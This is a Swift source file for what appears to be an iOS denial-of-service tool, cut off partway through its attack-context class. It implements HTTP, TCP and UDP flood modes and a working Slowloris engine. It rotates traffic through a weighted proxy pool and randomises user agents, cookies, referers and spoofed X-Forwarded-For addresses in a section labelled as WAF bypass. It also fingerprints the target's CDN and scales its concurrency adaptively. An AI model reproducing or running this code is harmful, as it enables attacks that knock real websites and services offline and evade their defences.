// Sources/Proxy/DDoSCore.swift
import Foundation
import Combine
import Network
import UIKit

// MARK: - Proxy

enum ProxyScheme: String { case http, https, socks5 }

struct ProxyConfig: Identifiable, Hashable {
    let id: String
    var scheme: ProxyScheme
    var host: String
    var port: Int
    var username: String?
    var password: String?

    init(scheme: ProxyScheme, host: String, port: Int,
         username: String? = nil, password: String? = nil) {
        self.scheme = scheme; self.host = host; self.port = port
        self.username = username; self.password = password
        var raw = "\(scheme.rawValue)://"
        if let u = username, let p = password { raw += "\(u):\(p)@" }
        if host.contains(":") { raw += "[\(host)]:\(port)" } else { raw += "\(host):\(port)" }
        self.id = raw
    }
    var display: String { id }
    var socksAuthUnsupported: Bool { scheme == .socks5 && username != nil }

    var connectionProxyDictionary: [AnyHashable: Any]? {
        let h = host.contains(":") ? "[\(host)]" : host
        switch scheme {
        case .http, .https:
            var d: [AnyHashable: Any] = [
                "HTTPEnable": 1, "HTTPProxy": h, "HTTPPort": port,
                "HTTPSEnable": 1, "HTTPSProxy": h, "HTTPSPort": port
            ]
            if let u = username, let p = password {
                d["HTTPProxyUsername"] = u; d["HTTPProxyPassword"] = p
                d["HTTPSProxyUsername"] = u; d["HTTPSProxyPassword"] = p
            }
            return d
        case .socks5:
            return ["SOCKSEnable": 1, "SOCKSProxy": h, "SOCKSPort": port, "SOCKSVersion": 5]
        }
    }
}

enum ProxyParser {
    static func parse(_ raw: String) -> ProxyConfig? {
        let line = raw.trimmingCharacters(in: .whitespacesAndNewlines)
        guard !line.isEmpty, !line.hasPrefix("#") else { return nil }
        var scheme: ProxyScheme = .http
        var rest = line
        if let r = line.range(of: "://") {
            scheme = ProxyScheme(rawValue: String(line[line.startIndex..<r.lowerBound]).lowercased()) ?? .http
            rest = String(line[r.upperBound...])
        }
        var user: String?; var pass: String?
        if let at = rest.lastIndex(of: "@") {
            let creds = String(rest[rest.startIndex..<at])
            rest = String(rest[rest.index(after: at)...])
            if let c = creds.firstIndex(of: ":") {
                user = String(creds[creds.startIndex..<c])
                pass = String(creds[creds.index(after: c)...])
            } else { user = creds }
        }
        let hp: (String, Int)?
        if rest.hasPrefix("[") {
            guard let close = rest.firstIndex(of: "]") else { return nil }
            let host = String(rest[rest.index(after: rest.startIndex)..<close])
            let after = rest[rest.index(after: close)...]
            guard after.hasPrefix(":"),
                  let port = Int(after.dropFirst()), (1...65535).contains(port),
                  !host.isEmpty else { return nil }
            hp = (host, port)
        } else {
            let parts = rest.split(separator: ":", omittingEmptySubsequences: false)
            if parts.count == 2, let p = Int(parts[1]), (1...65535).contains(p), !parts[0].isEmpty {
                hp = (String(parts[0]), p)
            } else if parts.count > 2, let p = Int(parts.last!), (1...65535).contains(p) {
                let h = parts.dropLast().joined(separator: ":")
                guard !h.isEmpty else { return nil }
                hp = (h, p)
            } else { return nil }
        }
        guard let (h, p) = hp else { return nil }
        return ProxyConfig(scheme: scheme, host: h, port: p, username: user, password: pass)
    }

    static func parseMany(_ text: String) -> [ProxyConfig] {
        var seen = Set<String>(); var out: [ProxyConfig] = []
        for l in text.split(whereSeparator: { $0 == "\n" || $0 == "\r" || $0 == "," || $0 == ";" }) {
            guard let p = parse(String(l)) else { continue }
            if seen.insert(p.id).inserted { out.append(p) }
        }
        return out
    }
}

// MARK: - Proxy health + pool (per-proxy concurrency limit)

struct ProxyHealth {
    var attempts: Int = 0
    var successes: Int = 0
    var latEWMA: Double = 0
    var okEWMA: Double = 0.5
    var consecutiveFails: Int = 0
    var cooldownUntil: Date = .distantPast
    var inFlight: Int = 0
    var score: Double {
        let base = Swift.max(0.05, Swift.min(1.0, okEWMA))
        let lat = latEWMA > 0 ? Swift.max(0.25, 1.0 - Swift.min(1.0, latEWMA / 4000.0)) : 1.0
        return base * lat
    }
}

final class ProxyPool {
    private let lock = NSLock()
    private var proxies: [ProxyConfig] = []
    private var health: [String: ProxyHealth] = [:]
    private let perProxyLimit: Int

    init(perProxyLimit: Int = 8) {
        self.perProxyLimit = Swift.max(1, perProxyLimit)
    }

    func set(_ list: [ProxyConfig]) {
        lock.lock()
        proxies = list.filter { !$0.socksAuthUnsupported }
        let ids = Set(proxies.map { $0.id })
        health = health.filter { ids.contains($0.key) }
        for p in proxies where health[p.id] == nil { health[p.id] = ProxyHealth() }
        lock.unlock()
    }
    func clear() { lock.lock(); proxies = []; health = [:]; lock.unlock() }
    var count: Int { lock.lock(); let c = proxies.count; lock.unlock(); return c }
    var cooling: Int {
        lock.lock(); let n = Date()
        let c = health.values.filter { $0.cooldownUntil > n }.count
        lock.unlock(); return c
    }
    func allHealth() -> [(ProxyConfig, ProxyHealth)] {
        lock.lock(); defer { lock.unlock() }
        return proxies.compactMap { p in health[p.id].map { (p, $0) } }
    }

    /// Returns nil if no proxy has capacity (all cooling or at per-proxy limit).
    func next() -> ProxyConfig? {
        lock.lock(); defer { lock.unlock() }
        guard !proxies.isEmpty else { return nil }
        let now = Date()
        var total = 0.0
        var cands: [(ProxyConfig, Double)] = []
        for p in proxies {
            let h = health[p.id] ?? ProxyHealth()
            if h.cooldownUntil > now { continue }
            if h.inFlight >= perProxyLimit { continue }
            let w = h.score
            if w <= 0 { continue }
            cands.append((p, w)); total += w
        }
        guard !cands.isEmpty, total > 0 else { return nil }
        var r = Double.random(in: 0..<total)
        for (p, w) in cands { r -= w; if r <= 0 { return p } }
        return cands.last?.0
    }

    func markInFlight(_ p: ProxyConfig) {
        lock.lock(); defer { lock.unlock() }
        var h = health[p.id] ?? ProxyHealth()
        h.inFlight += 1
        health[p.id] = h
    }
    func reportSuccess(_ p: ProxyConfig, latencyMs: Int) {
        lock.lock(); defer { lock.unlock() }
        var h = health[p.id] ?? ProxyHealth()
        h.attempts += 1; h.successes += 1
        h.consecutiveFails = 0
        h.inFlight = Swift.max(0, h.inFlight - 1)
        h.okEWMA = h.okEWMA * 0.75 + 0.25
        let v = Double(Swift.max(0, latencyMs))
        h.latEWMA = h.latEWMA == 0 ? v : h.latEWMA * 0.7 + v * 0.3
        health[p.id] = h
    }
    func reportFailure(_ p: ProxyConfig, hard: Bool) {
        lock.lock(); defer { lock.unlock() }
        var h = health[p.id] ?? ProxyHealth()
        h.attempts += 1; h.consecutiveFails += 1
        h.inFlight = Swift.max(0, h.inFlight - 1)
        h.okEWMA = h.okEWMA * 0.75
        if hard || h.consecutiveFails >= 3 {
            let cd = Swift.min(60.0, Double(5 * h.consecutiveFails))
            h.cooldownUntil = Date().addingTimeInterval(cd)
        }
        health[p.id] = h
    }
}

// MARK: - Store

@MainActor
final class ProxyStore: ObservableObject {
    @Published private(set) var count: Int = 0
    @Published private(set) var cooldownCount: Int = 0
    @Published private(set) var healthList: [(ProxyConfig, ProxyHealth)] = []
    @Published private(set) var socksAuthWarnings: Int = 0
    @Published var rawText: String = "" {
        didSet { UserDefaults.standard.set(rawText, forKey: Self.key) }
    }
    private static let key = "proxy.list.raw"
    let pool = ProxyPool(perProxyLimit: 8)
    private var timer: Timer?

    init() {
        rawText = UserDefaults.standard.string(forKey: Self.key) ?? ""
        reload()
        timer = Timer.scheduledTimer(withTimeInterval: 3, repeats: true) { [weak self] _ in
            Task { @MainActor in self?.refresh() }
        }
    }
    deinit { timer?.invalidate() }

    func reload() {
        let all = ProxyParser.parseMany(rawText)
        let valid = all.filter { !$0.socksAuthUnsupported }
        socksAuthWarnings = all.count - valid.count
        pool.set(valid)
        refresh()
    }
    func clear() { rawText = ""; pool.clear(); socksAuthWarnings = 0; refresh() }
    func refresh() {
        count = pool.count
        cooldownCount = pool.cooling
        healthList = pool.allHealth()
    }
}

// MARK: - Profiles

enum AttackMode: String, CaseIterable, Identifiable {
    case httpFlood = "HTTP Flood"
    case slowloris = "Slowloris"
    case tcpFlood = "TCP Flood"
    case udpFlood = "UDP Flood"
    var id: String { rawValue }
    var needsProxy: Bool { self == .httpFlood || self == .slowloris }
    var needsURLParsing: Bool { needsProxy }
}

enum AttackProfile: String, CaseIterable, Identifiable {
    case browser = "Tarayıcı", mobile = "Mobil", api = "API", aggressive = "Agresif", custom = "Özel"
    var id: String { rawValue }
    func headers() -> [String: String] {
        switch self {
        case .browser:
            return [
                "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8",
                "Accept-Language": "tr-TR,tr;q=0.9,en;q=0.8",
                "Accept-Encoding": "gzip, deflate, br",
                "Cache-Control": "no-cache", "Pragma": "no-cache",
                "Sec-Fetch-Dest": "document", "Sec-Fetch-Mode": "navigate",
                "Sec-Fetch-Site": "none", "Upgrade-Insecure-Requests": "1"
            ]
        case .mobile:
            return [
                "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
                "Accept-Language": "tr-TR,tr;q=0.9",
                "Accept-Encoding": "gzip, deflate, br",
                "Cache-Control": "no-cache"
            ]
        case .api:
            return ["Accept": "application/json, text/plain, */*",
                    "Accept-Language": "en-US,en;q=0.9", "Content-Type": "application/json"]
        case .aggressive:
            return ["Accept": "*/*", "Accept-Encoding": "identity", "Cache-Control": "no-store"]
        case .custom: return [:]
        }
    }
}

// MARK: - Utilities

final class LatencyWindow {
    private let lock = NSLock()
    private var buf: [Int] = []
    private let cap: Int
    init(cap: Int = 1000) { self.cap = cap }
    func add(_ v: Int) {
        guard v >= 0 else { return }
        lock.lock(); defer { lock.unlock() }
        buf.append(v); if buf.count > cap { buf.removeFirst(buf.count - cap) }
    }
    func snapshot() -> (p50: Int, p95: Int, p99: Int, avg: Double) {
        lock.lock(); let arr = buf; lock.unlock()
        guard !arr.isEmpty else { return (0, 0, 0, 0) }
        let s = arr.sorted(); let n = s.count
        func pct(_ p: Double) -> Int { s[Swift.min(n - 1, Int(Double(n) * p))] }
        return (pct(0.50), pct(0.95), pct(0.99), Double(s.reduce(0, +)) / Double(n))
    }
    func clear() { lock.lock(); buf.removeAll(); lock.unlock() }
}

final class ConcurrencyLimiter {
    private let lock = NSLock()
    private var active = 0
    private var target: Int
    private let maxTarget: Int
    private var inc = 0, dec = 0

    init(initial: Int, maxTarget: Int = 2048) {
        self.target = Swift.max(1, Swift.min(initial, maxTarget))
        self.maxTarget = Swift.max(1, maxTarget)
    }
    func tryAcquire() -> Bool {
        lock.lock(); defer { lock.unlock() }
        guard active < target else { return false }
        active += 1; return true
    }
    func release() { lock.lock(); active -= 1; lock.unlock() }
    func setTarget(_ t: Int) {
        lock.lock(); target = Swift.max(1, Swift.min(t, maxTarget)); lock.unlock()
    }
    func report(success: Bool) {
        lock.lock(); defer { lock.unlock() }
        if success {
            inc += 1; dec = 0
            if inc >= 20, target < maxTarget {
                target = Swift.min(maxTarget, target + Swift.max(1, target / 4)); inc = 0
            }
        } else {
            dec += 1; inc = 0
            if dec >= 5, target > 1 { target = Swift.max(1, target / 2); dec = 0 }
        }
    }
    var current: Int { lock.lock(); let v = target; lock.unlock(); return v }
    var activeCount: Int { lock.lock(); let v = active; lock.unlock(); return v }
}

final class TokenBucket {
    private let lock = NSLock()
    private var tokens: Double
    private var last: Date
    private var rate: Double
    private let burst: Double
    init(rate: Double) {
        self.rate = Swift.max(0.1, rate)
        self.burst = Swift.max(1, rate)
        self.tokens = self.burst
        self.last = Date()
    }
    private func refill() {
        let now = Date(); let dt = now.timeIntervalSince(last); last = now
        tokens = Swift.min(burst, tokens + dt * rate)
    }
    func tryTake() -> Bool {
        lock.lock(); defer { lock.unlock() }
        refill()
        if tokens >= 1 { tokens -= 1; return true }
        return false
    }
    /// Returns nil if token available; otherwise seconds to wait (capped at 5s).
    func waitTime() -> TimeInterval? {
        lock.lock(); defer { lock.unlock() }
        refill()
        guard tokens < 1 else { return nil }
        let w = (1 - tokens) / rate
        return Swift.min(5.0, Swift.max(0.001, w))
    }
}

final class LogRing {
    private let lock = NSLock()
    private var buf: [LogEntry] = []
    private let cap: Int
    init(cap: Int = 300) { self.cap = cap }
    func append(_ e: LogEntry) {
        lock.lock(); defer { lock.unlock() }
        buf.append(e); if buf.count > cap { buf.removeFirst(buf.count - cap) }
    }
    func snapshot() -> [LogEntry] { lock.lock(); let s = buf; lock.unlock(); return s }
    func clear() { lock.lock(); buf.removeAll(); lock.unlock() }
}

final class TimeSeries {
    private let lock = NSLock()
    private var points: [(Date, Double, Double)] = []
    private let cap: Int
    init(cap: Int = 180) { self.cap = cap }
    func add(rps: Double, errorRate: Double) {
        lock.lock(); defer { lock.unlock() }
        points.append((Date(), rps, errorRate))
        if points.count > cap { points.removeFirst(points.count - cap) }
    }
    func snapshot() -> [(Date, Double, Double)] { lock.lock(); let s = points; lock.unlock(); return s }
    func clear() { lock.lock(); points.removeAll(); lock.unlock() }
}

// MARK: - Random pools (WAF bypass)

enum RandomUA {
    static let pool: [String] = {
        var base = [
            "Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1",
            "Mozilla/5.0 (iPhone; CPU iPhone OS 16_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.6 Mobile/15E148 Safari/604.1",
            "Mozilla/5.0 (iPad; CPU OS 17_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1",
            "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_0) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Safari/605.1.15",
            "Mozilla/5.0 (Macintosh; Intel Mac OS X 13_5) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.6 Safari/605.1.15",
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/123.0.0.0 Safari/537.36",
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:124.0) Gecko/20100101 Firefox/124.0",
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:123.0) Gecko/20100101 Firefox/123.0",
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36 Edg/124.0.0.0",
            "Mozilla/5.0 (X11; Linux x86_64; rv:124.0) Gecko/20100101 Firefox/124.0",
            "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
            "Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Mobile Safari/537.36",
            "Mozilla/5.0 (Linux; Android 13; SM-S918B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Mobile Safari/537.36",
            "Mozilla/5.0 (Linux; Android 14; SM-S928B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Mobile Safari/537.36",
            "curl/8.6.0", "curl/8.5.0", "curl/8.4.0",
            "python-requests/2.31.0", "python-requests/2.32.0",
            "Go-http-client/1.1", "Go-http-client/2.0",
            "Wget/1.21.4"
        ]
        for major in 118...124 {
            for patch in [0, 50, 100, 150, 200] {
                base.append("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/\(major).0.\(patch * 10).0 Safari/537.36")
            }
        }
        return base
    }()
    static func next() -> String { pool.randomElement() ?? pool[0] }
}

enum RandomAccept {
    static let pool = [
        "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8",
        "text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8",
        "application/json, text/plain, */*",
        "*/*"
    ]
    static func next() -> String { pool.randomElement() ?? pool[0] }
}

enum RandomLang {
    static let pool = [
        "tr-TR,tr;q=0.9,en;q=0.8",
        "en-US,en;q=0.9",
        "en-GB,en;q=0.9,tr;q=0.8",
        "de-DE,de;q=0.9,en;q=0.8",
        "fr-FR,fr;q=0.9,en;q=0.8"
    ]
    static func next() -> String { pool.randomElement() ?? pool[0] }
}

enum RandomReferer {
    static let pool = [
        "https://www.google.com/", "https://www.google.com.tr/",
        "https://www.bing.com/", "https://duckduckgo.com/",
        "https://twitter.com/", "https://x.com/",
        "https://www.facebook.com/", "https://www.instagram.com/",
        "https://www.reddit.com/", "https://news.ycombinator.com/",
        "https://github.com/", "https://stackoverflow.com/"
    ]
    static func next() -> String { pool.randomElement() ?? pool[0] }
}

enum RandomSecCHUA {
    static let pool = [
        "\"Chromium\";v=\"124\", \"Google Chrome\";v=\"124\", \"Not-A.Brand\";v=\"99\"",
        "\"Chromium\";v=\"123\", \"Not.A/Brand\";v=\"24\", \"Google Chrome\";v=\"123\"",
        "\"Chromium\";v=\"122\", \"Not(A:Brand\";v=\"24\", \"Google Chrome\";v=\"122\"",
        "\"Microsoft Edge\";v=\"124\", \"Chromium\";v=\"124\", \"Not-A.Brand\";v=\"99\""
    ]
    static func next() -> String { pool.randomElement() ?? pool[0] }
}

enum RandomCookie {
    static func next() -> String {
        let sid = UUID().uuidString.replacingOccurrences(of: "-", with: "")
        let rand = Int.random(in: 100000...999999)
        return "session=\(sid); _ga=GA1.2.\(rand).\(Int(Date().timeIntervalSince1970)); _gid=GA1.2.\(rand)"
    }
}

enum RandomIPS {
    static func next() -> String {
        "\(Int.random(in: 1...223)).\(Int.random(in: 0...255)).\(Int.random(in: 0...255)).\(Int.random(in: 1...254))"
    }
}

// MARK: - Session delegate (race-safe)

final class ProxySessionDelegate: NSObject, URLSessionDataDelegate {
    let credUser: String?
    let credPass: String?
    let skipBody: Bool
    private let lock = NSLock()
    private var tasks: [Int: TaskState] = [:]

    struct TaskState {
        var response: HTTPURLResponse?
        var bytes: Int = 0
        var httpVersion: String?
        var completion: ((HTTPURLResponse?, Int, String?, Error?) -> Void)?
    }

    init(credUser: String?, credPass: String?, skipBody: Bool) {
        self.credUser = credUser; self.credPass = credPass; self.skipBody = skipBody
    }

    func register(taskIdentifier: Int,
                  completion: @escaping (HTTPURLResponse?, Int, String?, Error?) -> Void) {
        lock.lock()
        tasks[taskIdentifier] = TaskState(response: nil, bytes: 0, httpVersion: nil,
                                         completion: completion)
        lock.unlock()
    }

    func urlSession(_ session: URLSession, task: URLSessionTask,
                    didReceive challenge: URLAuthenticationChallenge,
                    completionHandler: @escaping (URLSession.AuthChallengeDisposition, URLCredential?) -> Void) {
        if challenge.protectionSpace.proxyType != nil,
           let u = credUser, let p = credPass {
            let cred = URLCredential(user: u, password: p, persistence: .forSession)
            completionHandler(.useCredential, cred)
        } else {
            completionHandler(.performDefaultHandling, nil)
        }
    }

    func urlSession(_ session: URLSession, task: URLSessionTask,
                    didFinishCollecting metrics: URLSessionTaskMetrics) {
        let proto = metrics.transactionMetrics.first?.networkProtocolName
        lock.lock()
        tasks[task.taskIdentifier]?.httpVersion = proto
        lock.unlock()
    }

    func urlSession(_ session: URLSession, dataTask: URLSessionDataTask,
                    didReceive response: URLResponse,
                    completionHandler: @escaping (URLSession.ResponseDisposition) -> Void) {
        lock.lock()
        tasks[dataTask.taskIdentifier]?.response = response as? HTTPURLResponse
        let skip = skipBody
        lock.unlock()
        completionHandler(skip ? .cancel : .allow)
    }

    func urlSession(_ session: URLSession, dataTask: URLSessionDataTask, didReceive data: Data) {
        lock.lock()
        tasks[dataTask.taskIdentifier]?.bytes += data.count
        lock.unlock()
    }

    func urlSession(_ session: URLSession, task: URLSessionTask, didCompleteWithError error: Error?) {
        lock.lock()
        let state = tasks.removeValue(forKey: task.taskIdentifier)
        lock.unlock()
        guard let state else { return }
        let nsErr = error as NSError?
        let ignoredCancel = skipBody && nsErr?.code == NSURLErrorCancelled && state.response != nil
        state.completion?(state.response, state.bytes, state.httpVersion,
                          ignoredCancel ? nil : error)
    }
}

// MARK: - Session cache (cap aligned with worker count)

final class SessionCache {
    private let lock = NSLock()
    private var cache: [String: URLSession] = [:]
    private var order: [String] = []
    private var cap: Int
    init(cap: Int = 512) { self.cap = cap }

    func setCap(_ newCap: Int) {
        lock.lock(); cap = Swift.max(1, newCap); lock.unlock()
    }

    func session(for key: String, build: () -> URLSession) -> URLSession {
        lock.lock()
        if let s = cache[key] {
            if let i = order.firstIndex(of: key) { order.remove(at: i); order.append(key) }
            lock.unlock(); return s
        }
        lock.unlock()
        let s = build()
        lock.lock()
        if let ex = cache[key] { lock.unlock(); s.invalidateAndCancel(); return ex }
        cache[key] = s; order.append(key)
        var evicted: URLSession?
        if order.count > cap {
            let old = order.removeFirst()
            evicted = cache.removeValue(forKey: old)
        }
        lock.unlock()
        evicted?.invalidateAndCancel()
        return s
    }

    func invalidateAll() {
        lock.lock()
        let all = Array(cache.values); cache.removeAll(); order.removeAll()
        lock.unlock()
        all.forEach { $0.invalidateAndCancel() }
    }
}

// MARK: - Stats / Log / Preset / Preflight

struct DDoSStats: Equatable {
    var sent = 0, success = 0, failed = 0, bytes = 0
    var rps: Double = 0, avgLatencyMs: Double = 0
    var p50 = 0, p95 = 0, p99 = 0, currentConcurrency = 0
    var startedAt = Date()
}

enum DDoSErrorKind: String, Hashable {
    case timeout, dns, refused, tls, proxy, cancelled
    case http4xx, http429, http5xx, other
}

struct LogEntry: Identifiable, Hashable {
    let id = UUID()
    let ts: Date
    let method: String
    let path: String
    let proxy: String
    let status: Int
    let ms: Int
    let bytes: Int
    let error: String?
    let httpVersion: String?
}

struct SessionReport: Codable {
    let startedAt: Date, endedAt: Date
    let target: String
    let sent, success, failed, bytes, p50, p95, p99: Int
    let avgRps: Double
    let errors: [String: Int]
}

struct PreflightInfo: Equatable {
    let status: Int?
    let server: String?
    let cdn: String?
    let httpVersion: String?
    let totalMs: Int
    let error: String?
}

struct AttackPreset: Codable, Identifiable, Hashable {
    var id = UUID()
    var name: String
    var mode: String
    var target: String
    var method: String
    var profile: String
    var headersText: String
    var bodyText: String
    var concurrency: Double
    var duration: Double
    var warmupSeconds: Double
    var randomizePath: Bool
    var adaptive: Bool
    var skipBody: Bool
    var rateLimitOn: Bool
    var rateLimitRPS: Double
    var autoStopOn: Bool
    var autoStopFailures: Double
    var methodRotation: Bool
    var headerRealism: Bool
    var retryMax: Double
    var wordlist: String
    var slowCount: Double
    var slowKeepAlive: Double
    var autoRecoveryOn: Bool
    // New modes (optional for backward compat)
    var tcpPort: Double? = nil
    var tcpPayloadSize: Double? = nil
    var udpPort: Double? = nil
    var udpPayloadSize: Double? = nil
    var udpPPS: Double? = nil
}

final class PresetStore {
    private static let key = "ddos.presets.v1"
    static func load() -> [AttackPreset] {
        guard let data = UserDefaults.standard.data(forKey: key) else { return [] }
        return (try? JSONDecoder().decode([AttackPreset].self, from: data)) ?? []
    }
    static func save(_ list: [AttackPreset]) {
        if let data = try? JSONEncoder().encode(list) {
            UserDefaults.standard.set(data, forKey: key)
        }
    }
}

enum Preflight {
    static func analyze(url: URL, timeout: TimeInterval = 15) async -> PreflightInfo {
        var req = URLRequest(url: url)
        req.httpMethod = "HEAD"
        req.timeoutInterval = timeout
        req.assumesHTTP3Capable = true
        let cfg = URLSessionConfiguration.ephemeral
        cfg.timeoutIntervalForRequest = timeout
        cfg.waitsForConnectivity = false
        let session = URLSession(configuration: cfg)
        defer { session.invalidateAndCancel() }
        let t0 = Date()
        do {
            let (_, resp) = try await session.data(for: req)
            let ms = Int(Date().timeIntervalSince(t0) * 1000)
            let http = resp as? HTTPURLResponse
            let h = (http?.allHeaderFields as? [String: String]) ?? [:]
            let lower = Dictionary(h.map { ($0.key.lowercased(), $0.value) },
                                   uniquingKeysWith: { first, _ in first })
            let server = lower["server"]
            let cdn = detectCDN(lower)
            return PreflightInfo(status: http?.statusCode, server: server, cdn: cdn,
                                 httpVersion: lower["alt-svc"], totalMs: ms, error: nil)
        } catch {
            return PreflightInfo(status: nil, server: nil, cdn: nil, httpVersion: nil,
                                 totalMs: Int(Date().timeIntervalSince(t0) * 1000),
                                 error: error.localizedDescription)
        }
    }
    private static func detectCDN(_ h: [String: String]) -> String? {
        if h["cf-ray"] != nil { return "Cloudflare" }
        if h["x-amz-cf-id"] != nil { return "CloudFront" }
        if (h["server"] ?? "").lowercased().contains("akamai") { return "Akamai" }
        if h["x-akamai-transformed"] != nil { return "Akamai" }
        if h["x-sucuri-id"] != nil { return "Sucuri" }
        if (h["server"] ?? "").lowercased().contains("cloudflare") { return "Cloudflare" }
        if h["x-fastly-request-id"] != nil { return "Fastly" }
        if h["x-cache"] != nil { return "CDN" }
        return nil
    }
}

// MARK: - Slowloris (TLS destekli)

final class SlowlorisEngine {
    private let lock = NSLock()
    private var connections: [UUID: NWConnection] = [:]
    private let queue = DispatchQueue(label: "slowloris.queue", attributes: .concurrent)
    private var active = false

    var connectionCount: Int { lock.lock(); let c = connections.count; lock.unlock(); return c }

    func start(host: String, port: UInt16, count: Int, keepAlive: TimeInterval,
               deadline: Date, tls: Bool) {
        active = true
        for _ in 0..<count {
            if !active { break }
            openOne(host: host, port: port, keepAlive: keepAlive, deadline: deadline, tls: tls)
        }
    }
    func stop() {
        active = false
        lock.lock()
        let all = Array(connections.values)
        connections.removeAll()
        lock.unlock()
        all.forEach { $0.cancel() }
    }
    private func makeParams(tls: Bool) -> NWParameters {
        if tls {
            let tlsOpt = NWProtocolTLS.Options()
            let tcpOpt = NWProtocolTCP.Options()
            tcpOpt.noDelay = true
            tcpOpt.connectionTimeout = 30
            return NWParameters(tls: tlsOpt, tcp: tcpOpt)
        } else {
            let tcpOpt = NWProtocolTCP.Options()
            tcpOpt.noDelay = true
            tcpOpt.connectionTimeout = 30
            return NWParameters(tls: nil, tcp: tcpOpt)
        }
    }
    private func openOne(host: String, port: UInt16, keepAlive: TimeInterval,
                         deadline: Date, tls: Bool) {
        guard let p = NWEndpoint.Port(rawValue: port) else { return }
        let conn = NWConnection(host: NWEndpoint.Host(host), port: p, using: makeParams(tls: tls))
        let id = UUID()
        lock.lock(); connections[id] = conn; lock.unlock()
        conn.stateUpdateHandler = { [weak self] state in
            guard let self else { return }
            switch state {
            case .ready:
                self.sendInitial(conn: conn, host: host, keepAlive: keepAlive,
                                 deadline: deadline, id: id)
            case .failed, .cancelled:
                self.cleanup(id: id)
            default: break
            }
        }
        conn.start(queue: queue)
        DispatchQueue.global().asyncAfter(deadline: .now() + Swift.max(0, deadline.timeIntervalSinceNow)) {
            conn.cancel()
            self.cleanup(id: id)
        }
    }
    private func sendInitial(conn: NWConnection, host: String, keepAlive: TimeInterval,
                             deadline: Date, id: UUID) {
        let req = "GET /\(UUID().uuidString.prefix(10)) HTTP/1.1\r\n" +
                  "Host: \(host)\r\n" +
                  "User-Agent: \(RandomUA.next())\r\n" +
                  "Accept: \(RandomAccept.next())\r\n" +
                  "Accept-Language: \(RandomLang.next())\r\n" +
                  "X-Forwarded-For: \(RandomIPS.next())\r\n"
        conn.send(content: req.data(using: .utf8), completion: .contentProcessed { [weak self] err in
            guard let self, err == nil, self.active else { return }
            self.keepAlive(conn: conn, keepAlive: keepAlive, deadline: deadline, id: id)
        })
    }
    private func keepAlive(conn: NWConnection, keepAlive: TimeInterval,
                           deadline: Date, id: UUID) {
        guard active, Date() < deadline else { conn.cancel(); cleanup(id: id); return }
        let pad = "X-Pad-\(Int.random(in: 0..<9999)): \(String(repeating: "a", count: Int.random(in: 200...800)))\r\n"
        conn.send(content: pad.data(using: .utf8), completion: .contentProcessed { [weak self] err in
            guard let self, err == nil, self.active else { return }
            DispatchQueue.global().asyncAfter(deadline: .now() + keepAlive) {
                self.keepAlive(conn: conn, keepAlive: keepAlive, deadline: deadline, id: id)
            }
        })
    }
    private func cleanup(id: UUID) {
        lock.lock(); connections.removeValue(forKey: id); lock.unlock()
    }
}

// MARK: - Attack Context

final class AttackContext {
    let limiter: ConcurrencyLimiter
    let bucket: TokenBucket?
    let sessionCache: SessionCache
    let pool: ProxyPool
    let baseConfig: URLSessionConfiguration
    let targets: [URL]
    let paths: [String]
    let rotateMethods: [String]
    let randomizeHeaders: Bool
    let randomizePath: Bool
    let useAdaptive: Bool
    let skipBody: Bool
    let retryMax: Int
    let autoStopThreshold: Int
    let autoRecovery: Bool
    let deadline: Date
    let warmupUntil: Date
    let finalConcurrency: Int
    let logRing: LogRing
    let latency: LatencyWindow
    private let cLock = NSLock()
    private var sentC = 0, okC = 0, failC = 0, bytesC = 0
    private var consecutive = 0
    private var recentOK = 0, recentTotal = 0
    private var errorsC: [DDoSErrorKind: Int] = [:]
    private var stopFlag = false
    private let onStop: @Sendable () -> Void

    init(limiter: ConcurrencyLimiter, bucket: TokenBucket?,
         sessionCache: SessionCache, pool: ProxyPool,
         baseConfig: URLSessionConfiguration, targets: [URL],
         paths: [String], rotateMethods: [String],
         randomizeHeaders: Bool, randomizePath: Bool, useAdaptive: Bool,
         skipBody: Bool, retryMax: Int, autoStopThreshold: Int,
         autoRecovery: Bool,
         deadline: Date, warmupUntil: Date, finalConcurrency: Int,
         logRing: LogRing, latency: LatencyWindow,
         onStop: @escaping @Sendable () -> Void) {
        self.limiter = limiter; self.bucket = bucket
        self.sessionCache = sessionCache; self.pool = pool
        self.baseConfig = baseConfig; self.targets = targets
        self.paths = paths; self.rotateMethods = rotateMethods
        self.randomizeHeaders = randomizeHeaders; self.randomizePath = randomizePath
        self.useAdaptive = useAdaptive; self.skipBody = skipBody; self.retryMax = retryMax
        self.autoStopThreshold = autoStopThreshold
        self.autoRecovery = autoRecovery
        self.deadline = deadline; self.warmupUntil = warmupUntil
        self.finalConcurrency = finalConcurrency
        self.logRing = logRing; self.latency = latency; self.onStop = onStop
    }

    func markStop() { cLock.lock(); stopFlag = true; cLock.unlock() }

